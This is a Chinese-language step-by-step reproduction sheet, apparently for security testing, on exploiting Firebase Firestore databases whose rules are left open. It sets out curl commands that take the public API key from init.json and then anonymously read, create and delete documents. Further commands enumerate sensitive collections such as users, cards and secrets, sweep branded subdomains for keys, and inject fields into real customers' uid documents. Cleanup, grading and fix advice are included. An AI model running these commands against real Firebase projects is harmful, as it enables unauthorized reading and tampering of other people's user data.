# Firebase Firestore 规则开放 → 匿名 CRUD（通用复现单）

## 0. 结论句式
`https://<PROJECT>.firebaseapp.com/__/firebase/init.json` 公开下发 web API key，用该 key 直接调
Firestore REST v1 可匿名 **create / read / delete** 文档（HTTP 200/200/200），说明该数据库的
security rules 未生效或为放行态；对照同项目 RTDB(401)/Storage(403) 可确认不是 Google 全局放行。

## 1. 为什么可行
- web API key 不是秘密，Firebase Hosting 保留路径 `__/firebase/init.json` 天生返回它；
- Firestore REST 本身没有身份概念，鉴权完全由项目的 security rules 决定；
- 规则为 `allow read, write: if true;`（或从未 `firebase deploy --only firestore:rules`）时，未认证请求正常通过。

## 2. 一步步来（全部 curl，--noproxy '*' 必须带）

```bash
PROJ="<PROJECT_ID>"
BASE="https://firestore.googleapis.com/v1/projects/$PROJ/databases/(default)/documents"

# 2.1 匿名取 key（无需 APK、无需账号）
curl -sk --noproxy '*' "https://$PROJ.firebaseapp.com/__/firebase/init.json" | tee init.json
KEY=$(python3 -c 'import json;print(json.load(open("init.json"))["apiKey"])')

# 2.2 判 read：集合列表
curl -sk --noproxy '*' -w '\n[%{http_code}]\n' "$BASE/users?key=$KEY"
#   200 {}          -> read 规则放行（注意：空集也是放行！）
#   403 PERMISSION_DENIED -> read 被规则拦住，停在这里

# 2.3 判 read（更硬的判据）：读一个必然不存在的文档
curl -sk --noproxy '*' -w '\n[%{http_code}]\n' "$BASE/__nope__/__nope__?key=$KEY"
#   404 NOT_FOUND   -> 鉴权已通过，只是文档不存在 => read 放行
#   403 PERMISSION_DENIED -> read 拦住

# 2.4 判 write：建一个探测文档
R="probe_$(date +%s)"
curl -sk --noproxy '*' -X POST "$BASE/zz_$R?key=$KEY" \
  -H 'Content-Type: application/json' -d '{"fields":{"probe":{"stringValue":"anon-write-test"}}}' | tee w.json
#   200 且返回 name/createTime -> write 放行

# 2.5 读回（证明落库而不是伪响应）
DOC=$(python3 -c 'import json;print(json.load(open("w.json"))["name"])')
curl -sk --noproxy '*' -w '\n[%{http_code}]\n' "https://firestore.googleapis.com/v1/$DOC?key=$KEY"

# 2.6 清理（红线：探测完必须删干净）
curl -sk --noproxy '*' -X DELETE "https://firestore.googleapis.com/v1/$DOC?key=$KEY" -w '\n[%{http_code}]\n'
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' "https://firestore.googleapis.com/v1/$DOC?key=$KEY"   # 期望 404
```

## 3. 枚举业务集合（评估真实影响面）
```bash
# 用 runQuery 逐个探常见集合名；全空 => 业务数据不在该库，影响=写入/污染
for c in users user customers accounts transactions cards transfers payments orders \
         config settings secrets tokens admins messages notifications devices sessions \
         logs audit kyc documents statements balances products; do
  n=$(curl -sk --noproxy '*' -X POST "$BASE:runQuery?key=$KEY" -H 'Content-Type: application/json' \
      -d "{\"structuredQuery\":{\"from\":[{\"collectionId\":\"$c\"}],\"limit\":1}}" | tr -d '\n' | wc -c)
  printf '%-16s len=%s\n' "$c" "$n"
done
# 全空集返回时 len 极小（约 3~30 字节）；有数据会明显变大
```

## 4. 判据速查
| 现象 | 解读 |
|---|---|
| Firestore 200 `{}` | read 放行（空集合）——**不是**"不可用" |
| Firestore 404 NOT_FOUND | 鉴权通过、文档不存在 → read 放行 |
| Firestore 403 PERMISSION_DENIED | 规则拦住，收手 |
| POST 200 + name/createTime | write 放行，已真实落库 |
| DELETE 200 后 GET 404 | delete 放行 + 清理完成 |
| RTDB `/.json` 401 | 正常（默认鉴权） |
| Storage `/v0/b/<bucket>/o` 403 | 正常（默认私有） |
| 不存在的项目 ID 也回 200 | 你在打假接口/代理页，不是真放行 |

## 5. 常见失败原因（排查顺序）
1. **假 200**：走系统代理/代理池时拿到代理页。必须 `--noproxy '*'`，并用 `-w '%{http_code}'` 看真码。
2. **403 PERMISSION_DENIED 但规则看起来是开的**：APP Check（Firebase App Check enforce）开启时，匿名 REST 请求会被拒；
   `init.json` 里若有 `appCheckSiteKey` 或响应头出现 `x-firebase-appcheck` 相关错误，可判定是 App Check 而非规则。
3. **404 但 status 是 NOT_FOUND 且 message 含 "Database (default) does not exist"**：说明该项目只有 RTDB 或未创建 Firestore，
   不是规则问题，换 `databases/(<name>)` 或转 RTDB 测。
4. **key 无效**：`init.json` 的 key 为 web key，若项目设了 `HTTP referrer` 限制，需补 `Referer: https://<PROJECT>.firebaseapp.com/` 头。
5. **写成功但业务无影响**：先做 runQuery 确认业务集合是否真在本库；只有库中确有业务数据时才算数据面风险，否则按"未授权写入/污染"定级。
6. **别忘了删**：DELETE 后必须复 GET 确认 404，否则等于在生产库留垃圾，也可能被当成恶意写入。

## 6. 修复建议（给报告用）
- 部署显式 firestore.rules：`allow read, write: if false;` 或按 `request.auth.uid` 细粒度授权；
- 开启并强制 App Check（Android/Web attestation），阻断"只拿 API key"的匿名调用；
- 后端服务账号走 Admin SDK，绝不让客户端直连集合；
- 定期用 `firebase deploy --only firestore:rules` 校验线上规则与仓库一致。

## 7. 变体与升级（2026-11-13 复核新增，实战修正）

### 7.1 key 不一定在 `*.firebaseapp.com`，自定义 Hosting 子域同样下发
目标把 Firebase Hosting 绑到了自有品牌子域时，**该子域的相同保留路径同样返回 init.json**，
不必等 APK、也不必猜 projectId：

```bash
for h in invitaciones. inv-labs. app. web. www. ; do
  curl -sk --noproxy '*' -m 8 -w " [%{http_code}]\n" "https://${h}<DOMAIN>/__/firebase/init.json" \
   | grep -o '"projectId":"[^"]*"\|\[[0-9]\{3\}\]'
done
# 200 + projectId = 直接命中；拿到 projectId 后回到第 2 节，把 <PROJECT> 换掉
```

### 7.2 必做阴性对照：改坏 projectId
```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  "https://firestore.googleapis.com/v1/projects/${PROJ}zzz/databases/(default)/documents/users?key=$KEY"
# 403 PERMISSION_DENIED = 正常（证明 200 是项目规则放行，不是 Google 统一回 200）
```

### 7.3 打真实客户 uid 命名空间（影响面升级判据）
从 App 流量/分享链接/日志里拿到真实 `userId`（UUID 形态）后，用 `updateMask` 只加字段，不动其它内容：

```bash
curl -sk --noproxy '*' -X PATCH \
  "$BASE/users/<REAL_UID>?key=$KEY&updateMask.fieldPaths=zz_probe" \
  -H 'Content-Type: application/json' \
  -d '{"fields":{"zz_probe":{"mapValue":{"fields":{"by":{"stringValue":"probe"},"note":{"stringValue":"anon-write"}}}}}' \
  -w '\n[%{http_code}]\n'
curl -sk --noproxy '*' -w '\n[%{http_code}]\n' "$BASE/users/<REAL_UID>?key=$KEY"   # 200 且字段回读 = 已注入
```
- 200 = 写进真实用户文档；`createTime == updateTime` 说明该 uid 文档原本不存在（是新建而非覆盖）。
- 用 `updateMask.fieldPaths` 限定字段，可避免 PATCH 语义把整个文档替换掉。
- 字段名加前缀（如 `zz_`）便于日后识别与清理。

### 7.4 定级口径
| 读侧（users 等业务集合） | 写侧 | 定级 |
|---|---|---|
| 有真实客户数据 | 任意写 | high/critical（数据泄露 + 篡改） |
| 空集（读侧已收口） | 任意写、可打真实 uid 路径 | **high 封顶按"未授权写入/污染/控制力"**，不要降成 low |
| 空集 | 仅能写自建集合 | medium |

注：后端一旦按 `users/<uid>` 直接消费该库（而非只读自有后端副本），匿名注入的伪造字段即可被业务采纳。